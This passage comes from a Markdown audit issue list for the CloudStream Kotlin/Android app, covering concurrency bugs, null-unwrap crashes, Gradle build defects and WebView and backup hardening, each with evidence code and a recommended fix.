          internalValue = value
          super.setValue(value)
      }

      override fun getValue(): T {
          return internalValue
      }
  }
  ```
- **Reproduction / Trigger**: Rapidly invoke `postValue` from worker threads while reading `getValue()` on the main thread. State diverges between observer callbacks and `getValue()`.
- **Impact Analysis**: UI and background thread state desynchronization.
- **Recommended Fix**:
  Add `@Volatile` and synchronize updates, or migrate to Kotlin Coroutines `MutableStateFlow`:
  ```kotlin
  class ConsistentLiveData<T>(private val defaultValue: T) : MutableLiveData<T>(defaultValue) {
      @Volatile
      private var internalValue: T = defaultValue
      private val lock = Any()

      override fun postValue(value: T) {
          synchronized(lock) {
              internalValue = value
              super.postValue(value)
          }
      }

      override fun setValue(value: T) {
          synchronized(lock) {
              internalValue = value
              super.setValue(value)
          }
      }
  }
  ```
- **Verification Command / Method**:
  Verify `ConsistentLiveData.kt` marks `internalValue` as `@Volatile` and synchronizes access.


---

#### - [x] [ISSUE-SEC-22] Insecure Default WebView File Access Permissions
- **File Path & Line Number(s)**: `library/src/androidMain/kotlin/com/lagradost/cloudstream3/network/WebViewResolver.android.kt:139-149`
- **Domain / Category**: Security, Network & Transport Robustness (Security)
- **Severity & Priority**: **Medium**
- **Description**: `WebView` instances created by `WebViewResolver` enable JavaScript and DOM storage without explicitly setting `settings.allowFileAccess = false` and `settings.allowContentAccess = false`. In untrusted web environments or rogue redirect chains executed during captcha/resolver runs, scripts can attempt to access local Android file URLs (`file:///android_asset/` or private app storage schemes).
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // library/src/androidMain/kotlin/com/lagradost/cloudstream3/network/WebViewResolver.android.kt:139-149
  settings.javaScriptEnabled = true
  settings.domStorageEnabled = true

  webViewUserAgent = settings.userAgentString
  if (userAgent != null) {
      settings.userAgentString = userAgent
  }
  ```
- **Reproduction / Trigger**: Navigate to an extractor that redirects through third-party ad networks inside `WebViewResolver`. The WebView settings permit local file and content access schemes.
- **Impact Analysis**: Local file access exposure in embedded WebView resolver instances.
- **Recommended Fix**:
  Explicitly harden WebView file access settings:
  ```kotlin
  settings.javaScriptEnabled = true
  settings.domStorageEnabled = true
  settings.allowFileAccess = false
  settings.allowContentAccess = false
  ```
- **Verification Command / Method**:
  Verify `WebViewResolver.android.kt:140` explicitly disables file and content access.

---

#### - [ ] [ISSUE-NET-05] Uncached Gofile Token Generation Exceeds API Rate Limits
- **File Path & Line Number(s)**: `library/src/commonMain/kotlin/com/lagradost/cloudstream3/extractors/Gofile.kt:28-33`
- **Domain / Category**: Security, Network & Transport Robustness (Network)
- **Severity & Priority**: **Medium**
- **Description**: Every call to `Gofile.getUrl()` issues an HTTP POST to `$mainApi/accounts` to create a new anonymous guest account, followed by fetching `config.js`. When a playlist contains 10–50 Gofile video streams, CloudStream fires dozens of simultaneous account creation requests, triggering HTTP 429 (Too Many Requests) and IP bans from Gofile's CDN.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // library/src/commonMain/kotlin/com/lagradost/cloudstream3/extractors/Gofile.kt:28-33
  val token = app.post(
      "$mainApi/accounts",
  ).parsedSafe<AccountResponse>()?.data?.token ?: return

  val globalRes = app.get("$mainUrl/dist/js/config.js").text
  val wt = Regex("""appdata\.wt\s*=\s*["']([^"']+)["']""").find(globalRes)?.groupValues?.get(1) ?: return
  ```
- **Reproduction / Trigger**: Open a folder or media item hosting 15+ Gofile streams. The rapid barrage of account creation requests triggers HTTP 429 rate limit errors.
- **Impact Analysis**: API rate limiting, IP bans, and stream resolution failure for Gofile links.
- **Recommended Fix**:
  Cache `token` and `wt` with a thread-safe timestamp-based TTL:
  ```kotlin
  private var cachedToken: Pair<String, Long>? = null
  private suspend fun getOrCreateToken(): String? {
      val (token, timestamp) = cachedToken ?: Pair("", 0L)
      if (token.isNotBlank() && System.currentTimeMillis() - timestamp < 3600_000L) {
          return token
      }
      val newToken = app.post("$mainApi/accounts").parsedSafe<AccountResponse>()?.data?.token
      if (newToken != null) cachedToken = Pair(newToken, System.currentTimeMillis())
      return newToken
  }
  ```
- **Verification Command / Method**:
  Verify `Gofile.kt` caches account tokens across requests.

---

#### - [ ] [ISSUE-PRP-05] Regex Force-Unwrap NPE in GogoHelper
- **File Path & Line Number(s)**: `library/src/commonMain/kotlin/com/lagradost/cloudstream3/extractors/GogoHelper.kt:85-88`
- **Domain / Category**: Multiplatform, Runtime & Parsing (Multiplatform / NPE)
- **Severity & Priority**: **Medium**
- **Description**: In `GogoHelper.kt`, the code executes `Regex("id=([^&]+)").find(iframeUrl)!!.groups[1]?.value`. If the iframe URL embeds the ID via query parameter formatting other than `id=...` (e.g. `?video_id=...` or `/e/ID`), `find(iframeUrl)!!` throws `NullPointerException`, terminating extractor execution instead of safely returning.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // library/src/commonMain/kotlin/com/lagradost/cloudstream3/extractors/GogoHelper.kt:85-88
  val iframeUrl = app.get(url).document.selectFirst("iframe")?.attr("src") ?: return
  val id = Regex("id=([^&]+)").find(iframeUrl)!!.groups[1]?.value ?: return
  ```
- **Reproduction / Trigger**: Pass an iframe URL that does not contain an explicit `id=` query parameter. The call throws `KotlinNullPointerException`.
- **Impact Analysis**: Extractor crash on minor URL variations.
- **Recommended Fix**:
  Use safe call operator:
  ```kotlin
  val id = Regex("id=([^&]+)").find(iframeUrl)?.groups?.get(1)?.value ?: return
  ```
- **Verification Command / Method**:
  Verify `GogoHelper.kt:86` does not use `!!`.

---

#### - [ ] [ISSUE-PRP-08] Force-Unwrap NPE on Null Input in JsUnpacker
- **File Path & Line Number(s)**: `library/src/commonMain/kotlin/com/lagradost/cloudstream3/utils/JsUnpacker.kt:15-18`
- **Domain / Category**: Multiplatform, Runtime & Parsing (Multiplatform / NPE)
- **Severity & Priority**: **Medium**
- **Description**: The constructor of `JsUnpacker` permits `packedJS: String?`. While `unpack()` safely checks `val js = packedJS ?: return null`, `detect()` uses `packedJS!!`. Any caller checking `JsUnpacker(null).detect()` crashes immediately with `NullPointerException`.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // library/src/commonMain/kotlin/com/lagradost/cloudstream3/utils/JsUnpacker.kt:15-18
  fun detect(): Boolean {
      val js = packedJS!!.replace(" ", "")
      return Regex("eval\(function\(p,a,c,k,e,[rd]").containsMatchIn(js)
  }
  ```
- **Reproduction / Trigger**: Invoke `JsUnpacker(null).detect()`. It throws `KotlinNullPointerException`.
- **Impact Analysis**: Crashes scrapers that test detection on potentially null scripts.
- **Recommended Fix**:
  ```kotlin
  fun detect(): Boolean {
      val js = packedJS?.replace(" ", "") ?: return false
      return Regex("eval\(function\(p,a,c,k,e,[rd]").containsMatchIn(js)
  }
  ```
- **Verification Command / Method**:
  Verify `JsUnpacker.kt:16` handles null `packedJS` gracefully.

---

#### - [ ] [ISSUE-PRP-10] Unhandled Hex Decode Exception in AesHelper
- **File Path & Line Number(s)**: `library/src/commonMain/kotlin/com/lagradost/cloudstream3/extractors/helper/AesHelper.kt:108-113`
- **Domain / Category**: Multiplatform, Runtime & Parsing (Multiplatform / Runtime)
- **Severity & Priority**: **Medium**
- **Description**: In `AesHelper.kt`, `String.hexToByteArray()` calls `check(length % 2 == 0) { "Must have an even length" }` and `it.toInt(16)`. If the input string has an odd length, `check(...)` throws `IllegalStateException`. If it contains non-hexadecimal characters, `it.toInt(16)` throws `NumberFormatException`. Callers expect parsing to fail gracefully rather than crashing the thread.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // library/src/commonMain/kotlin/com/lagradost/cloudstream3/extractors/helper/AesHelper.kt:108-113
  fun String.hexToByteArray(): ByteArray {
      check(length % 2 == 0) { "Must have an even length" }
      return chunked(2)
          .map { it.toInt(16).toByte() }
          .toByteArray()
  }
  ```
- **Reproduction / Trigger**: Pass an odd-length string or non-hex string to `hexToByteArray()`. An unhandled `IllegalStateException` or `NumberFormatException` is thrown.
- **Impact Analysis**: Extractor crash on malformed keys or IV strings.
- **Recommended Fix**:
  Return an empty array or null-safe result on invalid input:
  ```kotlin
  fun String.hexToByteArray(): ByteArray {
      if (length % 2 != 0) return byteArrayOf()
      return try {
          chunked(2).map { it.toInt(16).toByte() }.toByteArray()
      } catch (_: NumberFormatException) {
          byteArrayOf()
      }
  }
  ```
- **Verification Command / Method**:
  Verify `AesHelper.kt:108` returns `byteArrayOf()` on invalid hex input without throwing.

---

#### - [ ] [ISSUE-PRP-12] Force-Unwrap Crashes on Incomplete Trakt Metadata
- **File Path & Line Number(s)**: `library/src/commonMain/kotlin/com/lagradost/cloudstream3/metaproviders/TraktProvider.kt:128, 168`
- **Domain / Category**: Multiplatform, Runtime & Parsing (Multiplatform / NPE)
- **Severity & Priority**: **Medium**
- **Description**: Trakt API responses for obscure or newly indexed media items can omit `person.name` or `mediaDetails.title`. Both lines in `TraktProvider.kt` use `!!` (`name = it.person?.name!!` and `name = mediaDetails?.title!!`), causing unexpected `NullPointerException`s that abort loading the page.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // library/src/commonMain/kotlin/com/lagradost/cloudstream3/metaproviders/TraktProvider.kt:128, 168
  name = it.person?.name!!
  ...
  name = mediaDetails?.title!!
  ```
- **Reproduction / Trigger**: Load a Trakt list containing a newly created media entry without an English title or cast entry. The app throws `NullPointerException`.
- **Impact Analysis**: Failure to render Trakt lists containing entries with partial metadata.
- **Recommended Fix**:
  Provide safe fallbacks:
  ```kotlin
  name = it.person?.name.orEmpty()
  name = mediaDetails?.title ?: "Unknown"
  ```
- **Verification Command / Method**:
  Verify `TraktProvider.kt` does not use `!!` on `person?.name` or `mediaDetails?.title`.

---

#### - [ ] [ISSUE-PRP-14] Ktor URL Query Decoder Crash on Unescaped Percent Signs
- **File Path & Line Number(s)**: `library/src/commonMain/kotlin/com/lagradost/cloudstream3/utils/StringUtils.kt:7-9`
- **Domain / Category**: Multiplatform, Runtime & Parsing (Multiplatform / Runtime)
- **Severity & Priority**: **Medium**
- **Description**: Ktor's `decodeURLQueryComponent()` strictly enforces URL encoding grammar. If a video title or search term contains a raw `%` character that is not followed by two valid hexadecimal digits (e.g., `"Mob Psycho 100% Season 2"` or `"Discount 50%"`), `decodeURLQueryComponent()` throws `IllegalArgumentException: Malformed input: %...`, crashing search and metadata loading.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // library/src/commonMain/kotlin/com/lagradost/cloudstream3/utils/StringUtils.kt:7-9
  fun String.decodeUrl(): String {
      return this.decodeURLQueryComponent()
  }
  ```
- **Reproduction / Trigger**: Search for `"Mob Psycho 100%"` in any provider using `decodeUrl()`. The search throws `IllegalArgumentException`.
- **Impact Analysis**: Search crashes on titles containing percentage symbols.
- **Recommended Fix**:
  Add fallback exception handling:
  ```kotlin
  fun String.decodeUrl(): String {
      return try {
          this.decodeURLQueryComponent()
      } catch (_: IllegalArgumentException) {
          this
      }
  }
  ```
- **Verification Command / Method**:
  Verify `StringUtils.kt:8` catches `IllegalArgumentException`.

---

#### - [ ] [ISSUE-PRP-15] IndexOutOfBoundsException on Empty Android Clipboard
- **File Path & Line Number(s)**: `shared/src/androidMain/kotlin/com/lagradost/cloudstream4/ClipboardHelper.android.kt:7-8`
- **Domain / Category**: Multiplatform, Runtime & Parsing (Multiplatform / IndexOutOfBounds)
- **Severity & Priority**: **Medium**
- **Description**: In Android, `clipData` can be non-null with `itemCount == 0` (e.g. when non-text clips are cleared or initialized empty). Calling `getItemAt(0)` unconditionally throws `IndexOutOfBoundsException: index 0 out of bounds [0, 0)`.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // shared/src/androidMain/kotlin/com/lagradost/cloudstream4/ClipboardHelper.android.kt:7-8
  actual suspend fun Clipboard.getPlainText(): String? =
      getClipEntry()?.clipData?.getItemAt(0)?.text?.toString()
  ```
- **Reproduction / Trigger**: Invoke `Clipboard.getPlainText()` when clipboard contains an empty clip entry. The call throws `IndexOutOfBoundsException`.
- **Impact Analysis**: Crash during clipboard access in Compose shared screens.
- **Recommended Fix**:
  Guard with `itemCount > 0`:
  ```kotlin
  actual suspend fun Clipboard.getPlainText(): String? {
      val clip = getClipEntry()?.clipData ?: return null
      return if (clip.itemCount > 0) clip.getItemAt(0)?.text?.toString() else null
  }
  ```
- **Verification Command / Method**:
  Verify `ClipboardHelper.android.kt` checks `itemCount > 0`.

---

#### - [ ] [ISSUE-CON-05] Orphan Unmanaged `CoroutineScope` Leaks
- **File Path & Line Number(s)**: `library/src/commonMain/kotlin/com/lagradost/cloudstream3/utils/Coroutines.kt:19, 27`
- **Domain / Category**: Shared Concurrency & State Management (Concurrency)
- **Severity & Priority**: **Medium**
- **Description**: Every call to `.main` or `.ioSafe` instantiates an ad-hoc, untracked `CoroutineScope(workerDispatcher + SupervisorJob())`. These scopes are completely detached from Android/multiplatform lifecycle lifespans. Coroutines launched through these helpers cannot be cancelled en masse when a screen or activity is destroyed.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // library/src/commonMain/kotlin/com/lagradost/cloudstream3/utils/Coroutines.kt:19, 27
  fun <T> T.main(@MainThread work: suspend ((T) -> Unit)): Job {
      val value = this
      return CoroutineScope(Dispatchers.Main + SupervisorJob()).launchSafe {
          work(value)
      }
  }

  fun <T> T.ioSafe(@WorkerThread work: suspend (CoroutineScope.(T) -> Unit)): Job {
      val value = this
      return CoroutineScope(workerDispatcher + SupervisorJob()).launchSafe {
          work(value)
      }
  }
  ```
- **Reproduction / Trigger**: Launch long-running operations via `.ioSafe`. Destroy the caller. The coroutine continues executing detached from parent lifecycle.
- **Impact Analysis**: Orphaned background coroutine tasks and thread churn.
- **Recommended Fix**:
  Deprecate orphan scope creation and require passing structured scopes (`CoroutineScope`), or bind them to a global application-level supervisor scope with structured lifecycle management.
- **Verification Command / Method**:
  Verify coroutine helpers accept or bind to lifecycle-scoped jobs.

---

#### - [ ] [ISSUE-CON-06] Excessive Recomposition Storm in Compose `LazyList`
- **File Path & Line Number(s)**: `shared/src/commonMain/kotlin/com/lagradost/cloudstream4/compose/LazyList.kt:17-26`
- **Domain / Category**: Shared Concurrency & State Management (Concurrency / UI Performance)
- **Severity & Priority**: **Medium**
- **Description**: Reading `firstVisibleItemIndex` directly as the `LaunchedEffect` key causes coroutine teardown and recreation on every single item scrolled. As indicated by the `@Suppress("FrequentlyChangingValue")` annotation, this triggers recomposition storms, CPU churn, and frame drops during fast scrolling.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // shared/src/commonMain/kotlin/com/lagradost/cloudstream4/compose/LazyList.kt:17-26
  @Suppress("FrequentlyChangingValue")
  @Composable
  fun LazyListState.IsScrolling(up : Runnable, down : Runnable) {
      LaunchedEffect(firstVisibleItemIndex) {
          if(lastScrolledBackward) up.run()
      }
      LaunchedEffect(firstVisibleItemIndex) {
          if(lastScrolledForward) down.run()
      }
  }
  ```
- **Reproduction / Trigger**: Rapidly scroll through a Compose LazyList. Observe high CPU utilization and frame drops due to repeated `LaunchedEffect` cancellation and restart.
- **Impact Analysis**: Significant UI jank and battery consumption during list scrolling.
- **Recommended Fix**:
  Use `snapshotFlow`:
  ```kotlin
  @Composable
  fun LazyListState.IsScrolling(up: Runnable, down: Runnable) {
      LaunchedEffect(this) {
          snapshotFlow { firstVisibleItemIndex }
              .collect {
                  if (lastScrolledBackward) up.run()
                  if (lastScrolledForward) down.run()
              }
      }
  }
  ```
- **Verification Command / Method**:
  Verify `LazyList.kt` uses `snapshotFlow` rather than `firstVisibleItemIndex` as `LaunchedEffect` key.

---

#### - [ ] [ISSUE-CON-07] Fatal Crash on Missing `OnBackPressedDispatcher`
- **File Path & Line Number(s)**: `shared/src/androidMain/kotlin/com/lagradost/cloudstream4/compose/ComposeFragment.kt:45-48`
- **Domain / Category**: Shared Concurrency & State Management (Concurrency / Runtime)
- **Severity & Priority**: **Medium**
- **Description**: When `ComposeFragment` or its composables are rendered in detached view hierarchies (such as custom Dialogs, Android system overlays, or Jetpack Compose tooling previews), `LocalOnBackPressedDispatcherOwner.current` is `null`. `checkNotNull` immediately throws `IllegalStateException`.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // shared/src/androidMain/kotlin/com/lagradost/cloudstream4/compose/ComposeFragment.kt:45-48
  val backDispatcher = checkNotNull(LocalOnBackPressedDispatcherOwner.current) {
      "No OnBackPressedDispatcherOwner was provided via LocalOnBackPressedDispatcherOwner"
  }.onBackPressedDispatcher
  ```
- **Reproduction / Trigger**: Render composables inside a DialogFragment or Jetpack Compose Preview. The component throws `IllegalStateException: No OnBackPressedDispatcherOwner was provided`.
- **Impact Analysis**: Component crash in preview environments or non-Activity window tokens.
- **Recommended Fix**:
  Safely resolve the dispatcher with a null fallback:
  ```kotlin
  val backDispatcher = LocalOnBackPressedDispatcherOwner.current?.onBackPressedDispatcher
  CompositionLocalProvider(
      LocalBackPress provides { backDispatcher?.onBackPressed() },
      DeviceLayout.LocalLayout provides layoutFlag
  ) { content() }
  ```
- **Verification Command / Method**:
  Verify `ComposeFragment.kt:45` safely checks for null dispatcher.

---

#### - [ ] [ISSUE-CON-08] Broken Sorting Invariant on Hidden->Shown Item Update
- **File Path & Line Number(s)**: `shared/src/commonMain/kotlin/com/lagradost/cloudstream4/state/ImmutableState.kt:410-420`
- **Domain / Category**: Shared Concurrency & State Management (Concurrency / Logic)
- **Severity & Priority**: **Medium**
- **Description**: When an update changes an item's state from hidden to shown (`newFiltered.size > filtered.size`), line 414 passes the old stale `item` rather than `newItem` to `addItemAt`. If the sorting comparator depends on fields modified during the update, the binary search calculates the insertion index based on outdated values, inserting the item at an incorrect index in the UI list.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // shared/src/commonMain/kotlin/com/lagradost/cloudstream4/state/ImmutableState.kt:410-420
  } else {
      /** Hidden -> Shown, we only need to insert it to the sorted list */
      return copy(
          data = newData, filtered = newFiltered, sorted = addItemAt(
              key = key,
              item = item,
              data = newData,
              sorted = sorted,
              sortedBy = sortedBy
          )
      )
  }
  ```
- **Reproduction / Trigger**: Update a hidden plugin or repository entry to visible with altered sort criteria. The item is inserted at the wrong index in the sorted list.
- **Impact Analysis**: List sorting invariant violation in Compose state holders.
- **Recommended Fix**:
  Pass `item = newItem`:
  ```kotlin
  sorted = addItemAt(
      key = key,
      item = newItem,
      data = newData,
      sorted = sorted,
      sortedBy = sortedBy
  )
  ```
- **Verification Command / Method**:
  Verify `ImmutableState.kt:414` passes `item = newItem`.

---

#### - [ ] [ISSUE-BLD-12] Unchecked File List Access in Prerelease Signing Configuration
- **File Path & Line Number(s)**: `app/build.gradle.kts:92-94`
- **Domain / Category**: Build Systems, CI/CD & Tooling (Gradle)
- **Severity & Priority**: **Medium**
- **Description**: In `app/build.gradle.kts`, `val prereleaseStoreFile: File? = File(tmpFilePath).listFiles()?.first()` attempts to locate the signing keystore file. If the directory `~/work/_temp/keystore/` exists but contains no keystore files (e.g. during a CI run where the keystore was omitted or cleaned), `listFiles()` returns an empty array `[]`. Calling `.first()` throws `java.util.NoSuchElementException: Array is empty`, breaking the build during the configuration phase.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // app/build.gradle.kts:92-94
  val tmpFilePath = System.getProperty("user.home") + "/work/_temp/keystore/"
  val prereleaseStoreFile: File? = File(tmpFilePath).listFiles()?.first()
  ```
- **Reproduction / Trigger**: Create empty directory `~/work/_temp/keystore/` and run `./gradlew help`. The configuration phase crashes with `NoSuchElementException: Array is empty`.
- **Impact Analysis**: Build configuration failure on CI runners when keystore files are omitted.
- **Recommended Fix**:
  Use `.firstOrNull()`:
  ```kotlin
  val prereleaseStoreFile: File? = File(tmpFilePath).listFiles()?.firstOrNull()
  ```
- **Verification Command / Method**:
  Verify `app/build.gradle.kts:93` uses `firstOrNull()`.

---

#### - [ ] [ISSUE-BLD-13] In-Process Kotlin Compilation Strategy Causing Daemon Heap Pressure
- **File Path & Line Number(s)**: `gradle.properties:11`
- **Domain / Category**: Build Systems, CI/CD & Tooling (Gradle)
- **Severity & Priority**: **Medium**
- **Description**: Compiling Kotlin in-process inside the Gradle Daemon (`kotlin.compiler.execution.strategy=in-process`) causes compiler caches, symbol tables, and compiler plugins to share the main daemon heap. In large multiplatform builds containing Android and JVM targets, this causes Metaspace memory leaks and triggers `OutOfMemoryError: Metaspace` on CI runners and developer workstations.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```properties
  # gradle.properties:11
  kotlin.compiler.execution.strategy=in-process
  ```
- **Reproduction / Trigger**: Run `./gradlew testDebugUnitTest assemblePrereleaseRelease` in sequence. The daemon runs out of Metaspace memory and terminates.
- **Impact Analysis**: Gradle daemon crashes, build failures, and memory exhaustion during multi-task compilation.
- **Recommended Fix**:
  Use the default out-of-process daemon strategy:
  ```properties
  kotlin.compiler.execution.strategy=daemon
  ```
- **Verification Command / Method**:
  Verify `gradle.properties:11` sets strategy to `daemon`.


---

### Section 3.4: Low Severity Issues


#### - [ ] [ISSUE-BLD-07] Trailing Colons in Dokka Project Dependency Declarations
- **Exact File Path & Line Number(s)**: `docs/build.gradle.kts:7-8`
- **Domain / Category**: Build, Test, Lint & Tooling
- **Severity & Priority**: **Low**
- **Description**: In `docs/build.gradle.kts`, project dependency notations contain trailing colons (`dokka(project(":app:"))`, `dokka(project(":library:"))`). While currently accepted by Gradle, this non-standard syntax violates Gradle path conventions and risks breaking future plugin upgrades.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // docs/build.gradle.kts:7-8
  dependencies {
      dokka(project(":app:"))
      dokka(project(":library:"))
  }
  ```
- **Reproduction / Trigger**: Run `.\gradlew.bat docs:dokkaGeneratePublicationHtml`.
- **Impact Analysis**: Syntactic defect risking build failures in future Gradle releases.
- **Recommended Fix**:
  Remove trailing colons:
  ```kotlin
  dependencies {
      dokka(project(":app"))
      dokka(project(":library"))
  }
  ```
- **Verification Command / Method**:
  Verify `docs/build.gradle.kts:7-8`.

---

#### - [ ] [ISSUE-BLD-08] Deprecated Object `SettingsProvidersScreen` Leaking Into Common Code
- **Exact File Path & Line Number(s)**:
  - `app/src/main/java/com/lagradost/cloudstream3/ui/settings/SettingsProvidersScreen.kt:20-25`
  - `app/src/main/java/com/lagradost/cloudstream3/ui/settings/SettingsGeneralScreen.kt:30`
  - `app/src/main/java/com/lagradost/cloudstream3/ui/settings/SettingsProviders2.kt:7`
  - `app/src/main/java/com/lagradost/cloudstream3/ui/settings/extensions/ExtensionsScreen.kt:114`
- **Domain / Category**: Build, Test, Lint & Tooling
- **Severity & Priority**: **Low**
- **Description**: `TvType.toStringRes()` was embedded inside `object SettingsProvidersScreen`, which itself was marked `@Deprecated`. Importing `toStringRes()` causes compiler deprecation warnings across `SettingsGeneralScreen.kt`, `SettingsProviders2.kt`, and `ExtensionsScreen.kt`.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```
  w: .../SettingsGeneralScreen.kt:30:8 'object SettingsProvidersScreen : SearchableSettings' is deprecated. This setting was merged into other places.
  ```
- **Reproduction / Trigger**: Run `.\gradlew.bat compileStableDebugKotlin`.
- **Impact Analysis**: Clutters build logs with avoidable deprecation warnings.
- **Recommended Fix**:
  Move `fun TvType.toStringRes()` to a top-level function in a shared UI utility file.
- **Verification Command / Method**:
  Run `.\gradlew.bat compileStableDebugKotlin` and verify warnings are eliminated.

---

#### - [ ] [ISSUE-BLD-09] Unhandled Network / JSON Failure in Locales Automation Script
- **Exact File Path & Line Number(s)**: `.github/locales.py:14`
- **Domain / Category**: Build, Test, Lint & Tooling
- **Severity & Priority**: **Low**
- **Description**: `.github/locales.py` fetches ISO mapping data via `requests.get(ISO_MAP_URL, timeout=300).json()` without exception handling or response status code verification.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```python
  # .github/locales.py:14
  iso_map = requests.get(ISO_MAP_URL, timeout=300).json()
  ```
- **Reproduction / Trigger**: Run `.github/workflows/update_locales.yml` when GitHub or the raw URL endpoint returns HTTP 429 or 502.
- **Impact Analysis**: Python script crashes, aborting the automated locale sync workflow.
- **Recommended Fix**:
  Wrap `requests.get` in a try-except block with fallback to local cached language definitions.
- **Verification Command / Method**:
  Inspect `.github/locales.py:14` for exception handling.

---

#### - [ ] [ISSUE-BLD-10] Target / Compile SDK Discrepancy & Android Lint Warning
- **Exact File Path & Line Number(s)**:
  - `gradle/libs.versions.toml:68-69`
  - `app/build.gradle.kts:108`
- **Domain / Category**: Build, Test, Lint & Tooling
- **Severity & Priority**: **Low**
- **Description**: `libs.versions.toml` declares `compileSdk = "37"` and `targetSdk = "36"`. Android SDK 37 is an unreleased preview SDK, and Android Lint flags an `OldTargetApi` warning on `targetSdk = 36`.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```toml
  # gradle/libs.versions.toml:68-69
  compileSdk = "37"
  targetSdk = "36"
  ```
- **Reproduction / Trigger**: Run `.\gradlew.bat lint`.
- **Impact Analysis**: Lint warning noise and potential CI emulator initialization failures on unreleased API levels.
- **Recommended Fix**:
  Align `compileSdk` and `targetSdk` to current stable platform releases (e.g. 35 or 36).
- **Verification Command / Method**:
  Inspect `gradle/libs.versions.toml:68-69`.

---

#### - [ ] [ISSUE-COR-23] PackageInstaller Passes -1 Bytes to Progress Callback on EOF
- **Exact File Path & Line Number(s)**: `app/src/main/java/com/lagradost/cloudstream3/utils/PackageInstaller.kt:101-107`
- **Domain / Category**: Core Logic, Concurrency & State Management
- **Severity & Priority**: **Low**
- **Description**: In `PackageInstaller.kt`, `inputStream.read(buffer)` returns `-1` when the end of stream is reached. The code invokes `installProgress.invoke(bytesRead)` before checking whether `bytesRead >= 0`, passing `-1` to the progress callback.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // PackageInstaller.kt:101-107
  var bytesRead = inputStream.read(buffer)
  while (bytesRead >= 0) {
      outputStream.write(buffer, 0, bytesRead)
      bytesRead = inputStream.read(buffer)
      installProgress.invoke(bytesRead) // Invoked with -1 on EOF!
  }
  ```
- **Reproduction / Trigger**: Install an update or extension APK.
- **Impact Analysis**: May cause progress bar UI glitches or negative progress percentage calculations.
- **Recommended Fix**:
  Only invoke `installProgress` when `bytesRead > 0`:
  ```kotlin
  while (bytesRead >= 0) {
      outputStream.write(buffer, 0, bytesRead)
      bytesRead = inputStream.read(buffer)
      if (bytesRead > 0) installProgress.invoke(bytesRead)
  }
  ```
- **Verification Command / Method**:
  Inspect `PackageInstaller.kt:106`.

---

#### - [ ] [ISSUE-COR-24] CloudStreamApp ExceptionHandler Infinite Crash-Restart Loop
- **Exact File Path & Line Number(s)**: `app/src/main/java/com/lagradost/cloudstream3/CloudStreamApp.kt:80-88, 62-67`
- **Domain / Category**: Core Logic, Concurrency & State Management
- **Severity & Priority**: **Low**
- **Description**: `CloudStreamApp.kt` sets an uncaught exception handler that creates a restart task via `Intent.makeRestartActivityTask(comp)` and exits. If a fatal crash occurs during application startup (e.g. static initialization error), the app restarts instantly in an infinite crash loop.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // CloudStreamApp.kt:80-88
  ExceptionHandler(filesDir.resolve("last_error")) {
      val launchIntent = ctx.packageManager.getLaunchIntentForPackage(ctx.packageName)
      launchIntent?.component?.let { comp ->
          ctx.startActivity(Intent.makeRestartActivityTask(comp))
      }
  }
  ...
  onError()
  exitProcess(1)
  ```
- **Reproduction / Trigger**: Trigger an uncaught exception during `Application.onCreate()`.
- **Impact Analysis**: Device battery drain and user inability to open the app or access settings to clear cache.
- **Recommended Fix**:
  Track crash frequency using a timestamp threshold in `last_error`. If the last crash occurred less than 10 seconds ago, do not automatically restart.
- **Verification Command / Method**:
  Verify crash throttling logic in `CloudStreamApp.kt:80-88`.

---

#### - [ ] [ISSUE-SEC-15] Unhandled JSON/HTTP Parsing Crashes and Scraper NPEs
- **Exact File Path & Line Number(s)**:
  - `app/src/main/java/com/lagradost/cloudstream3/utils/InAppUpdater.kt:159-161, 175`
  - `library/src/commonMain/kotlin/com/lagradost/cloudstream3/utils/UnshortenUrl.kt:70, 144`
  - `library/src/commonMain/kotlin/com/lagradost/cloudstream3/extractors/ContentXExtractor.kt:18, 36`
- **Domain / Category**: Security, Network & Client Robustness
- **Severity & Priority**: **Low**
- **Description**: Parsers and scrapers perform raw non-null assertions (`!!`) on remote DOM queries and deserialize JSON without checking HTTP status codes (e.g., GitHub rate limits returning 403 HTML/JSON).
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // InAppUpdater.kt:159
  val response = parseJson<Array<GithubRelease>>(app.get(releaseUrl, headers = headers).text).toList()

  // UnshortenUrl.kt:70
  val ysmm = Regex("""var ysmm =.*;?""").find(html)!!.value
  ```
- **Reproduction / Trigger**: Check for updates when rate-limited, or extract links when DOM changes.
- **Impact Analysis**: Scraper crashes, coroutine cancellation, and broken update notifications.
- **Recommended Fix**:
  Check `response.isSuccessful` and replace `!!` assertions with safe navigation (`?.`) and fallback handling.
- **Verification Command / Method**:
  Inspect `InAppUpdater.kt:159` and `UnshortenUrl.kt:70`.

---

#### - [ ] [ISSUE-SEC-16] Involuntary Repository Injection via Poisoned Backup Files
- **Exact File Path & Line Number(s)**: `app/src/main/java/com/lagradost/cloudstream3/utils/BackupUtils.kt:56-114`
- **Domain / Category**: Security, Network & Client Robustness
- **Severity & Priority**: **Low**
- **Description**: `BackupUtils.nonTransferableKeys` omits `REPOSITORIES_KEY`. If a user restores a shared backup file from an untrusted source, the backup can silently register arbitrary third-party plugin repositories in `DataStore`.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // BackupUtils.kt:56-65
  private val nonTransferableKeys = listOf(
      // REPOSITORIES_KEY is omitted!
  )
  ```
